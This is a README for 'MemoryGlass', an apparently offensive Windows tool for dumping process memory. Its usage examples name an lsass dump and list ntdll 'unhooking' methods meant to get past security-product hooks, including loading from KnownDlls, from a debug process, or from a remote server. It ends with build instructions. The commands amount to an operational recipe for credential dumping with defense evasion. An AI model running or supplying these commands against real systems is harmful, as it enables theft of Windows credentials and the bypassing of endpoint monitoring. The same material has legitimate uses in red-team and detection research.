# [Blog for technical overview](https://www.undefinedbehaviors.com/)


## Usage Examples

### Basic Dump (No Unhooking)

```bash
# Creates proc_<PID>.dmp in current directory
MemoryGlass.exe

# Custom filename
MemoryGlass.exe lsass_dump.dmp
```

### With Unhooking Methods

```bash
# Load from disk
MemoryGlass.exe dump.dmp disk

# Load from KnownDlls (cleanest method)
MemoryGlass.exe dump.dmp knowndlls

# Extract from debug process
MemoryGlass.exe dump.dmp debugproc notepad.exe

# Download from remote server
MemoryGlass.exe dump.dmp download http://192.168.1.100/ntdll.dll
```

---

## Building the Tool

### Requirements

- Visual Studio 2022 or later
- .NET Framework 4.8.1
- Platform target: x64 (64-bit)
- Administrator rights to run

### Build Steps

1. Open `MemoryGlass.sln` in Visual Studio
2. Set configuration to **Release**, platform to **x64**
3. Enable **Allow unsafe code** in project properties:
   - Right-click project → Properties → Build → Check "Allow unsafe code"
4. Build (Ctrl+Shift+B)

Or via command line:

```bash
msbuild MemoryGlass.sln /p:Configuration=Release /p:Platform=x64
```
